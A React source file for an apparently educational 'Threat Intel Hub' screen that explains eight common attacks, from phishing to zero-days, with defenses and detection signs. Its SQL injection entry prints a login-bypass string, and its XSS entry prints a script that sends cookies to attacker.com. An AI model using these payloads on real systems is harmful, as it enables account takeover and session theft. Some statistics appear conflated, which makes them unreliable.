import React, { useState, lazy, Suspense } from 'react';
import Card from '../ui/Card';
import Button from '../ui/Button';
import { Icon } from '../ui/Icon';
import AttackAnimation from '../ui/AttackAnimation';
import ThreatDetailModal from '../ui/ThreatDetailModal';
import Loader from '../ui/Loader';

const EnhancedAttackAnimation = lazy(() => import('../ui/EnhancedAttackAnimation'));

interface ThreatIntelScreenProps {
    onBack: () => void;
}

interface Attack {
    type: string;
    title: string;
    description: string;
    howItWorks: string;
    defense: string;
    detailedExplanation: string;
    realWorldExamples: string[];
    technicalDetails: string;
    preventionSteps: string[];
    detectionSigns: string[];
    impact: string;
    color: string;
}

const attacks: Attack[] = [
    {
        type: 'PHISHING',
        title: 'Phishing Attack',
        description: 'A fraudulent attempt to obtain sensitive information by disguising as a trustworthy entity in electronic communication.',
        howItWorks: 'Attackers send deceptive emails, SMS messages (Smishing), or use QR codes (Quishing) that lead to malicious websites. These sites often mimic legitimate login pages to steal credentials.',
        defense: 'Always verify the sender and scrutinize URLs before clicking. Be wary of urgent or threatening language. Use multi-factor authentication (MFA) wherever possible.',
        detailedExplanation: `Phishing is one of the most common and effective cyberattacks. Attackers craft convincing messages that appear to come from legitimate sources like banks, social media platforms, or even colleagues.

The attack typically follows this flow:
1. Attacker sends a malicious email with urgent messaging
2. Victim clicks on the embedded link
3. A fake login page (identical to the real one) is displayed
4. Victim enters their credentials
5. Credentials are sent to the attacker
6. Attacker now has access to the victim's account

Modern phishing attacks are highly sophisticated, using real company logos, matching color schemes, and convincing language. Some even use domain names that are only slightly different from legitimate ones (like "g00gle.com" instead of "google.com").`,
        realWorldExamples: [
            'The 2016 Democratic National Committee email breach started with a spear-phishing attack',
            'Google and Facebook were scammed out of $100 million through phishing emails impersonating a vendor',
            'COVID-19 phishing scams increased by 600% in 2020, targeting remote workers',
        ],
        technicalDetails: `Protocol: SMTP (email), HTTP/HTTPS (web)
Attack Vector: Social Engineering
Payload: Credential harvesting forms, malware downloads
Common Tools: GoPhish, SET (Social Engineer Toolkit)
Detection: Email header analysis, URL inspection, sandbox testing`,
        preventionSteps: [
            'Enable Multi-Factor Authentication (MFA) on all accounts',
            'Hover over links to preview the actual URL before clicking',
            'Look for HTTPS and the padlock icon in the browser',
            'Be suspicious of urgent requests for sensitive information',
            'Verify unexpected emails by contacting the sender directly',
            'Use password managers to prevent entering credentials on fake sites',
            'Keep your browser and security software updated',
        ],
        detectionSigns: [
            'Unexpected emails requesting urgent action',
            'Spelling and grammar errors in professional communications',
            'Generic greetings like "Dear Customer" instead of your name',
            'Mismatched or suspicious sender email addresses',
            'Links that don\'t match the claimed destination',
            'Requests for sensitive information via email',
        ],
        impact: 'Phishing attacks can lead to identity theft, financial loss, data breaches, and unauthorized access to corporate networks. The average cost of a successful phishing attack on a mid-sized company is $1.6 million.',
        color: '#ef4444',
    },
    {
        type: 'MITM',
        title: 'Man-in-the-Middle (MitM)',
        description: 'An attack where the attacker secretly relays and possibly alters communications between two parties who believe they are directly communicating.',
        howItWorks: 'An attacker positions themselves between a user and a legitimate service, often on unsecured Wi-Fi. They intercept all communication, allowing them to read, inject, and modify data.',
        defense: 'Avoid unsecured public Wi-Fi. Look for HTTPS (the lock icon) on all websites. Use a reputable VPN to encrypt your network traffic.',
        detailedExplanation: `A Man-in-the-Middle attack occurs when an attacker intercepts communication between two parties without their knowledge. This is particularly dangerous on public Wi-Fi networks.

Attack flow:
1. User connects to public/compromised Wi-Fi
2. Attacker intercepts the connection
3. User requests to connect to a website (e.g., bank.com)
4. Attacker intercepts and relays the request
5. Attacker receives the response from bank.com
6. Attacker can read/modify the data before passing it to the user
7. User receives the (potentially modified) response

The victim is completely unaware that their traffic is being intercepted. The attacker can capture passwords, session tokens, credit card numbers, and other sensitive data. They can even inject malicious code into the traffic.`,
        realWorldExamples: [
            'In 2015, Lenovo laptops shipped with Superfish adware that performed MitM attacks on users',
            'Public Wi-Fi at hotels and airports are frequent targets for MitM attacks',
            'The NSA\'s QUANTUM program allegedly performed MitM attacks at internet scale',
        ],
        technicalDetails: `Protocol: HTTP, HTTPS (with certificate issues), DNS
Attack Vector: ARP spoofing, DNS spoofing, Wi-Fi eavesdropping
Common Tools: Ettercap, Cain & Abel, mitmproxy, Wireshark
Detection: Certificate warnings, unexpected network behavior, SSL/TLS inspection`,
        preventionSteps: [
            'Always use HTTPS websites (look for the padlock icon)',
            'Use a VPN when on public Wi-Fi networks',
            'Avoid accessing sensitive accounts on public networks',
            'Enable HSTS (HTTP Strict Transport Security) in your browser',
            'Pay attention to certificate warnings',
            'Use end-to-end encrypted messaging apps',
            'Keep your device and software updated',
        ],
        detectionSigns: [
            'Browser certificate warnings',
            'Unexpected disconnections or slow network performance',
            'Websites suddenly not loading correctly',
            'Being logged out of accounts unexpectedly',
            'Strange network behavior or unfamiliar devices on the network',
        ],
        impact: 'MitM attacks can expose all unencrypted traffic, leading to credential theft, session hijacking, and data manipulation. Attackers can capture login credentials, financial information, and personal communications.',
        color: '#f59e0b',
    },
    {
        type: 'BITB',
        title: 'Browser-in-the-Browser (BitB)',
        description: 'A sophisticated phishing technique where attackers create a fake browser window within a real browser window to simulate a legitimate SSO pop-up.',
        howItWorks: 'A user clicks a link, and the malicious page uses HTML/CSS to draw a fake pop-up window that looks exactly like a real SSO prompt from Google, Microsoft, etc.',
        defense: 'Try to drag the "pop-up" window. A real SSO window is a separate system window and can be moved anywhere on your screen. A fake BitB window is trapped within the parent browser tab.',
        detailedExplanation: `Browser-in-the-Browser is an evolution of traditional phishing that specifically targets Single Sign-On (SSO) authentication flows. It's incredibly deceptive because the fake window looks pixel-perfect.

How it works in detail:
1. User visits a compromised or malicious website
2. User clicks "Login with Google/Microsoft/Facebook"
3. Instead of opening a real browser window, the site displays a fake window created entirely with HTML, CSS, and JavaScript
4. The fake window includes a fake address bar showing "accounts.google.com"
5. User enters their credentials, believing they're on the real Google login page
6. Credentials are sent directly to the attacker's server
7. The fake window closes, and the user is "logged in" to the site

The key to this attack is that modern web technologies allow creating very convincing replicas of browser windows, complete with shadows, animations, and realistic address bars.`,
        realWorldExamples: [
            'Security researcher mr.d0x first demonstrated BitB attacks in 2022',
            'Crypto phishing campaigns have extensively used BitB techniques',
            'Corporate credential harvesting operations increasingly use BitB for Office 365 targeting',
        ],
        technicalDetails: `Technology: HTML5, CSS3, JavaScript
Attack Vector: Social engineering + UI spoofing
Framework: Pure CSS/JS, no plugins required
Detection: Window dragging test, developer tools inspection, URL bar interaction`,
        preventionSteps: [
            'Try to drag the login window outside the browser tab',
            'Click on the address bar - fake windows won\'t let you interact with it',
            'Check if the window has proper system-level window controls',
            'Use password managers that auto-fill based on the actual domain',
            'Enable hardware security keys for SSO authentication',
            'Be cautious of unexpected login prompts',
            'Verify the actual browser URL before entering credentials',
        ],
        detectionSigns: [
            'Unable to drag the login window outside the browser tab',
            'Address bar that doesn\'t respond to clicks',
            'No browser menu or native window controls',
            'The "window" scrolls with the page content',
            'Missing browser extension icons in the fake window',
        ],
        impact: 'BitB attacks can compromise SSO accounts, giving attackers access to multiple services at once. Since many people use SSO for work accounts, this can lead to corporate data breaches and business email compromise.',
        color: '#8b5cf6',
    },
    {
        type: 'RANSOMWARE',
        title: 'Ransomware',
        description: 'Malicious software designed to block access to a computer system until a sum of money is paid.',
        howItWorks: 'Ransomware encrypts the victim\'s files, making them inaccessible. The attackers then demand a ransom, usually in cryptocurrency, in exchange for the decryption key.',
        defense: 'Maintain regular, offline backups of important data. Be cautious of email attachments and software downloads. Keep your operating system and antivirus software updated.',
        detailedExplanation: `Ransomware is one of the most damaging types of malware, with attacks costing billions annually. Once infected, victims face a difficult choice: pay the ransom or lose their data forever.

Attack lifecycle:
1. Initial infection (phishing email, compromised website, or software vulnerability)
2. Ransomware establishes persistence on the system
3. It scans for valuable files (documents, photos, databases)
4. Files are encrypted using strong encryption (typically AES-256)
5. Original files are securely deleted
6. A ransom note is displayed with payment instructions
7. Attackers may threaten to publish or delete data if not paid
8. Even if paid, there's no guarantee of receiving the decryption key

Modern ransomware often includes "double extortion" where attackers also steal data before encrypting it, threatening to leak sensitive information if the ransom isn't paid.`,
        realWorldExamples: [
            'WannaCry (2017) infected over 200,000 computers across 150 countries, causing $4 billion in damages',
            'Colonial Pipeline (2021) paid $4.4 million ransom after their systems were encrypted',
            'The city of Baltimore spent over $18 million recovering from a ransomware attack',
        ],
        technicalDetails: `Encryption: AES-256, RSA-2048
Delivery: Email attachments, exploit kits, RDP brute force
Payment: Bitcoin, Monero (cryptocurrencies)
Common Families: REvil, Ryuk, LockBit, Maze
Persistence: Registry modifications, scheduled tasks`,
        preventionSteps: [
            'Maintain offline, disconnected backups (3-2-1 rule)',
            'Keep all software and operating systems patched',
            'Use endpoint detection and response (EDR) solutions',
            'Implement network segmentation to limit spread',
            'Disable macros in Office documents by default',
            'Train employees to recognize phishing attempts',
            'Limit user privileges and use principle of least privilege',
            'Monitor for unusual file system activity',
        ],
        detectionSigns: [
            'Files suddenly have strange extensions (.encrypted, .locked)',
            'Cannot open previously accessible files',
            'Ransom note text files appearing on the desktop',
            'Unusual CPU or disk activity',
            'Suspicious network traffic to unknown IPs',
            'Unexpected system slowdowns',
        ],
        impact: 'Ransomware can cause complete business shutdown, permanent data loss, regulatory fines, reputational damage, and costs averaging $4.62 million per incident. Recovery can take weeks or months.',
        color: '#dc2626',
    },
    {
        type: 'SQL_INJECTION',
        title: 'SQL Injection',
        description: 'A code injection technique that exploits vulnerabilities in an application\'s database layer by inserting malicious SQL commands.',
        howItWorks: 'Attackers input malicious SQL code into form fields or URLs. If the application doesn\'t properly validate input, the malicious code is executed by the database.',
        defense: 'Use parameterized queries and prepared statements. Validate and sanitize all user inputs. Apply principle of least privilege to database accounts.',
        detailedExplanation: `SQL Injection is one of the oldest and most dangerous web vulnerabilities. Despite being well-known, it remains prevalent due to poor coding practices.

How it works:
1. Application has a login form that checks credentials with SQL
2. Normal query: SELECT * FROM users WHERE username='admin' AND password='pass123'
3. Attacker inputs: username: admin' OR '1'='1' --
4. Resulting query: SELECT * FROM users WHERE username='admin' OR '1'='1' --' AND password='...'
5. The OR '1'='1' always evaluates to true
6. The -- comments out the rest of the query
7. Attacker gains access without knowing the password

Advanced SQL injection can:
- Extract entire databases
- Modify or delete data
- Execute administrative operations
- Read sensitive files from the server
- Execute operating system commands (in some configurations)`,
        realWorldExamples: [
            'The 2008 Heartland Payment Systems breach exposed 130 million credit cards via SQL injection',
            'Sony Pictures hack (2011) compromised 1 million accounts through SQL injection',
            'The 7-Eleven hack used SQL injection to steal 130 million credit card numbers',
        ],
        technicalDetails: `Vulnerability Type: CWE-89 (Improper Neutralization of SQL)
Attack Vectors: Forms, URLs, cookies, HTTP headers
Exploitation: Union-based, Error-based, Blind, Time-based blind
Tools: sqlmap, Havij, jSQL Injection
Detection: WAF signatures, input validation testing`,
        preventionSteps: [
            'Use parameterized queries (prepared statements)',
            'Implement input validation and sanitization',
            'Use stored procedures with parameterized inputs',
            'Apply principle of least privilege for database accounts',
            'Use Web Application Firewalls (WAF)',
            'Perform regular security code reviews',
            'Keep database systems updated and patched',
            'Disable detailed error messages in production',
        ],
        detectionSigns: [
            'Unusual database queries in logs',
            'Database errors exposed to users',
            'Unexpected authentication bypasses',
            'Sudden data modifications or deletions',
            'Slow database performance',
            'WAF alerts for SQL injection patterns',
        ],
        impact: 'SQL injection can lead to complete database compromise, exposing millions of customer records, financial data, and intellectual property. Average breach costs exceed $3.9 million.',
        color: '#3b82f6',
    },
    {
        type: 'XSS',
        title: 'Cross-Site Scripting (XSS)',
        description: 'An injection attack where malicious scripts are injected into trusted websites, executing in victims\' browsers.',
        howItWorks: 'Attackers inject malicious JavaScript into web applications that don\'t properly validate user input. When other users view the page, the script executes in their browser.',
        defense: 'Sanitize and encode all user inputs. Implement Content Security Policy (CSP). Use frameworks with built-in XSS protection. Validate input on both client and server side.',
        detailedExplanation: `Cross-Site Scripting allows attackers to execute arbitrary JavaScript in victims' browsers, giving them significant control over the user's session and data.

Types of XSS:
1. Stored XSS: Malicious script is permanently stored on the target server (database, message forum, comment field)
2. Reflected XSS: Script is embedded in a URL and reflects back immediately
3. DOM-based XSS: Vulnerability exists in client-side code rather than server-side

Example attack flow:
1. Attacker finds a comment section that doesn't sanitize input
2. Attacker posts: <script>document.location='http://attacker.com/steal?cookie='+document.cookie</script>
3. When victims view the comment, the script executes
4. Their session cookies are sent to the attacker
5. Attacker can now impersonate the victim

XSS can steal session tokens, redirect users to phishing sites, modify page content, log keystrokes, and perform actions on behalf of the user.`,
        realWorldExamples: [
            'British Airways (2018) suffered a Magecart attack (XSS-based) affecting 380,000 customers',
            'MySpace Samy worm (2005) used XSS to spread to over 1 million users in 20 hours',
            'TweetDeck XSS vulnerability (2014) spread a self-retweeting worm',
        ],
        technicalDetails: `Vulnerability Type: CWE-79 (Improper Neutralization of Input)
Attack Vectors: User inputs, URL parameters, HTTP headers
Payload Types: JavaScript, VBScript, HTML injection
Tools: XSSer, BeEF (Browser Exploitation Framework)
Detection: Manual testing, automated scanners, CSP violations`,
        preventionSteps: [
            'Encode all user-generated content before display',
            'Implement Content Security Policy (CSP) headers',
            'Use modern frameworks with automatic XSS protection',
            'Validate input on both client and server side',
            'Use HTTPOnly and Secure flags on cookies',
            'Apply context-aware output encoding',
            'Regularly scan applications for XSS vulnerabilities',
        ],
        detectionSigns: [
            'Unexpected popups or redirects on your website',
            'User reports of strange behavior',
            'CSP violation reports',
            'Unusual JavaScript execution in browser console',
            'Session hijacking incidents',
        ],
        impact: 'XSS attacks can lead to account takeover, data theft, malware distribution, and website defacement. They\'re found in approximately 40% of web applications.',
        color: '#10b981',
    },
    {
        type: 'DDoS',
        title: 'Distributed Denial of Service (DDoS)',
        description: 'An attack that overwhelms a target system with traffic from multiple sources, making it unavailable to legitimate users.',
        howItWorks: 'Attackers use a botnet (network of compromised devices) to flood a target with massive amounts of traffic, overwhelming servers and making services unavailable.',
        defense: 'Use DDoS mitigation services and Content Delivery Networks (CDN). Implement rate limiting and traffic filtering. Have an incident response plan ready.',
        detailedExplanation: `DDoS attacks are designed to overwhelm and disable online services by flooding them with traffic from multiple sources simultaneously.

Attack types:
1. Volumetric attacks: Flood bandwidth with massive traffic (UDP floods, ICMP floods)
2. Protocol attacks: Exploit weaknesses in network protocols (SYN floods, Ping of Death)
3. Application layer attacks: Target web applications (HTTP floods, Slowloris)

How it works:
1. Attacker controls a botnet of thousands/millions of compromised devices
2. Attacker commands botnet to send requests to target simultaneously
3. Target server receives more requests than it can handle
4. Legitimate users cannot access the service
5. Service remains down until attack stops or mitigation is implemented

Modern DDoS attacks can exceed 1 Tbps (terabit per second), enough to overwhelm even major internet infrastructure. IoT devices are frequently used in botnets due to weak security.`,
        realWorldExamples: [
            'The Mirai botnet (2016) launched 1 Tbps attacks using IoT devices, taking down major internet services',
            'GitHub (2018) suffered the largest recorded DDoS at 1.35 Tbps',
            'Amazon Web Services (2020) mitigated a 2.3 Tbps attack',
        ],
        technicalDetails: `Attack Types: Volumetric, Protocol, Application Layer
Common Methods: UDP flood, SYN flood, HTTP flood, Slowloris
Amplification: DNS, NTP, SSDP, Memcached reflection
Botnet Size: Thousands to millions of devices
Tools: LOIC, HOIC, Mirai variants`,
        preventionSteps: [
            'Use DDoS mitigation services (Cloudflare, Akamai, AWS Shield)',
            'Implement rate limiting and traffic filtering',
            'Use Content Delivery Networks (CDN) to distribute traffic',
            'Configure network equipment to drop malformed packets',
            'Maintain excess bandwidth and server capacity',
            'Have an incident response plan ready',
            'Monitor traffic patterns for anomalies',
        ],
        detectionSigns: [
            'Sudden spike in traffic from unusual sources',
            'Server performance degradation or crashes',
            'Legitimate users unable to access services',
            'High number of requests from single IP ranges',
            'Unusual patterns in traffic (all same user agent, etc.)',
        ],
        impact: 'DDoS attacks cause revenue loss from downtime (average $300,000/hour for e-commerce), reputational damage, and customer churn. Extended attacks can cost millions in mitigation and lost business.',
        color: '#f97316',
    },
    {
        type: 'ZERO_DAY',
        title: 'Zero-Day Exploit',
        description: 'An attack that exploits a previously unknown vulnerability in software before the vendor has released a patch.',
        howItWorks: 'Attackers discover and exploit software vulnerabilities before they\'re publicly known. Since no patch exists, systems remain vulnerable until the vendor releases a fix.',
        defense: 'Keep all software updated. Use vulnerability scanners and intrusion detection systems. Implement defense-in-depth strategies. Monitor for unusual behavior.',
        detailedExplanation: `Zero-day exploits are among the most dangerous attacks because they target vulnerabilities that are unknown to the software vendor and security community. "Zero-day" means zero days to fix - the vendor has had zero days to create a patch.

Lifecycle:
1. Attacker discovers a previously unknown vulnerability
2. Attacker develops an exploit without reporting it
3. Exploit is used to attack systems (sometimes sold on dark web for millions)
4. Eventually, the attack is detected or reported
5. Vendor becomes aware and begins developing a patch
6. Patch is released (can take weeks or months)
7. Users must install the patch (many delay or never update)

During this window, all systems are vulnerable. Zero-days are highly valuable, with prices ranging from $100,000 to $2.5 million on underground markets. Nation-state actors and sophisticated cybercriminal groups are primary users of zero-day exploits.`,
        realWorldExamples: [
            'Stuxnet (2010) used four zero-day exploits to sabotage Iranian nuclear facilities',
            'Microsoft Exchange vulnerabilities (2021) were exploited as zero-days by Chinese hackers',
            'Log4Shell (2021) Java vulnerability was exploited before patches were available',
        ],
        technicalDetails: `Discovery: Fuzzing, code analysis, reverse engineering
Exploitation: Buffer overflows, RCE, privilege escalation
Value: $100k - $2.5M on underground markets
Detection: Behavioral analysis, anomaly detection, honeypots
Common Targets: Browsers, OS kernels, popular applications`,
        preventionSteps: [
            'Apply security patches immediately when released',
            'Use application whitelisting to block unauthorized code',
            'Implement Endpoint Detection and Response (EDR)',
            'Enable automatic updates where possible',
            'Use virtual patching through WAF or IPS',
            'Practice principle of least privilege',
            'Segment networks to limit exploit spread',
            'Monitor for unusual system behavior',
        ],
        detectionSigns: [
            'Unusual system crashes or errors',
            'Unexpected privilege escalations',
            'Unknown processes running',
            'Anomalous network traffic',
            'Security software alerts for suspicious behavior',
            'Memory corruption errors',
        ],
        impact: 'Zero-day exploits can compromise entire networks, steal sensitive data, and cause significant damage before detection. They\'re used in advanced persistent threats (APTs) and nation-state attacks.',
        color: '#6366f1',
    },
];

const ThreatIntelScreen: React.FC<ThreatIntelScreenProps> = ({ onBack }) => {
    const [selectedAttack, setSelectedAttack] = useState<Attack | null>(null);

    return (
        <div className="w-full max-w-6xl mx-auto animate-fade-in-down p-4">
            <div className="absolute left-5 top-5">
            <Button onClick={onBack} variant="secondary">
                {/* <Icon name="arrow-left" className="w-5 h-5" /> */}
                Home
            </Button>
            </div>
            <header className="text-center mb-10">
                <div className="flex justify-center items-center gap-4 mb-2">
                    <Icon name="brain" className="w-12 h-12 text-brand-accent" />
                    <h1 className="text-5xl font-bold text-brand-light tracking-tight font-display text-glow">
                        Threat Intel Hub
                    </h1>
                </div>
                <p className="text-lg text-brand-subtle font-mono">
                    Click any attack to explore detailed mechanics and prevention strategies
                </p>
            </header>

            <div className="grid gap-6 md:grid-cols-2 lg:grid-cols-2 mb-8">
                {attacks.map((attack, index) => (
                    <Card
                        key={attack.type}
                        className="overflow-hidden !p-0 cursor-pointer hover:scale-[1.02] transition-all duration-300 group"
                        onClick={() => setSelectedAttack(attack)}
                    >
                        <div className="flex flex-col h-full">
                            <div
                                className="h-48 p-6 flex items-center justify-center grid-bg border-b border-brand-accent/20 group-hover:border-brand-accent/40 transition-colors duration-300"
                                style={{
                                    background: `linear-gradient(135deg, ${attack.color}10 0%, ${attack.color}05 100%)`,
                                }}
                            >
                                <Suspense fallback={<Loader />}>
                                    <AttackAnimation attackType={attack.type as any} />
                                </Suspense>
                            </div>
                            <div className="p-6 flex-1 flex flex-col">
                                <h2
                                    className="text-2xl font-bold font-display mb-2 group-hover:text-glow transition-all duration-300"
                                    style={{ color: attack.color }}
                                >
                                    {attack.title}
                                </h2>
                                <p className="text-brand-subtle text-sm mb-4 flex-1 line-clamp-3">
                                    {attack.description}
                                </p>
                                <div className="flex items-center gap-2 text-brand-accent text-sm font-semibold group-hover:gap-3 transition-all duration-300">
                                    <span>Learn More</span>
                                    <Icon name="arrow-right" className="w-4 h-4 group-hover:translate-x-1 transition-transform duration-300" />
                                </div>
                            </div>
                        </div>
                    </Card>
                ))}
            </div>

            {selectedAttack && (
                <ThreatDetailModal
                    isOpen={!!selectedAttack}
                    onClose={() => setSelectedAttack(null)}
                    threat={selectedAttack}
                >
                    <Suspense fallback={<Loader />}>
                        <EnhancedAttackAnimation attackType={selectedAttack.type as any} isDetailed={true} />
                    </Suspense>
                </ThreatDetailModal>
            )}
        </div>
    );
};

export default ThreatIntelScreen;
